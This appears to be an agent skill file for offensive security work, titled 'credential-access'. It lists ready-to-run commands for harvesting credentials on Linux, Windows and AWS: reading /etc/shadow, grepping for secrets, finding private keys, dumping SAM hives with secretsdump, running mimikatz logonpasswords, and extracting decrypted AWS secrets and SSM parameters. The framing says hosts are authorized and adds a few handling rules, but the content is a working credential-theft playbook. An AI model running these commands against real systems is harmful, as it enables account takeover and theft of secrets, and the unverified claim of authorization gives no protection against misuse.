---
name: credential-access
description: Use when harvesting credentials, hashes, tickets, tokens, and secrets from authorized hosts and cloud environments.
---

# Credential Access (4th Platoon — BlackOps Unit)

## Linux
```bash
cat /etc/shadow 2>/dev/null
grep -RInE 'password|passwd|api_key|token|secret' /home /var/www /opt 2>/dev/null
find / -name 'id_rsa' -o -name '*.pem' -o -name '.env' 2>/dev/null
```

## Windows
```powershell
reg save HKLM\SAM sam.hiv; reg save HKLM\SYSTEM system.hiv
impacket-secretsdump -sam sam.hiv -system system.hiv LOCAL
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
cmdkey /list
```

## Cloud
```bash
aws secretsmanager list-secrets
aws ssm get-parameters-by-path --path / --recursive --with-decryption
```

## Rules
- Store loot in an encrypted archive with 0600 permissions.
- Never print plaintext credentials in the final report unless asked.
- Rotate any credential you use, if authorized.
- Do not exfiltrate personal data unrelated to the objective.

## Output
Credential type, source host, privilege, validation status, storage path.
